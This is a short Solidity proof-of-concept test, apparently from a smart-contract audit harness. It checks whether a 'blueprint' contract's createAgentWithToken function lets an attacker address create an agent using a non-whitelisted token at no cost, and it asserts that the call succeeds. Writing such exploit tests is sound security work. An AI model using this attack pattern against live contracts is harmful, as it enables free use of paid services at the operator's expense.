// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        // mockToken is NOT enabled as a payment address (no addPaymentAddress call)
        // Attempt to create an agent with this unknown token for free.
        vm.prank(attacker);
        bool ok;
        try blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "https://server.example",
            address(mockToken)
        ) returns (bytes32) {
            ok = true;
        } catch {
            ok = false;
        }

        // Vulnerability hypothesis: unknown token accepted at zero cost.
        assertTrue(ok, "createAgentWithToken rejected unknown token");
    }
}
